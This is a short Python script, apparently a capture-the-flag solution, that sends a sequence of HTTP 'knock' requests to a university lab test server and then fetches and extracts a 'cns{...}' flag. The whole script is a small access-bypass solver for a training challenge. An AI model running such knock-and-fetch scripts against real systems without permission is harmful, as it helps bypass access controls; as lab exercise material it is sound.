import requests
import re

BASE = "http://cns-test.idlab.uantwerpen.be"
SEQUENCE = [9001, 9002, 9003]

session = requests.Session()
for poort in SEQUENCE:
    session.get(f"{BASE}/knock/{poort}", timeout=10)

r = session.get(f"{BASE}/flag", timeout=10)
print(r.text)

match = re.search(r"cns\{[^}]*\}", r.text)
print("FLAG:", match.group(0) if match else "niet gevonden")